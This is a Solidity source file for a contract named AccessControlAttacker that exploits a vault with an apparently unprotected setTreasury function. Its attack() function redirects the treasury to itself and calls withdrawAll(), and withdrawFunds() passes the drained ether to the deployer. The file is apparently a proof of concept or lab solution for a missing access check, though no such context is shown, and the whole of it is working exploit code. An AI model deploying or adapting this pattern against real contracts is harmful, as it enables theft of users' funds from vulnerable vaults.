// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.38;

interface IAccessControlVault {
    function setTreasury(address newTreasury) external;
    function withdrawAll() external;
}

contract AccessControlAttacker {
    address public immutable owner;
    IAccessControlVault public immutable vault;

    constructor(IAccessControlVault _vault) {
        owner = msg.sender;
        vault = _vault;
    }

    function attack() external {
        vault.setTreasury(address(this));
        vault.withdrawAll();
    }

    function withdrawFunds() external {
        require(msg.sender == owner, "Not authorized");
        uint256 amount = address(this).balance;
        require(amount > 0, "No funds");

        (bool success,) = payable(owner).call{value: amount}("");
        require(success, "Transfer failed");
    }

    receive() external payable {}
}
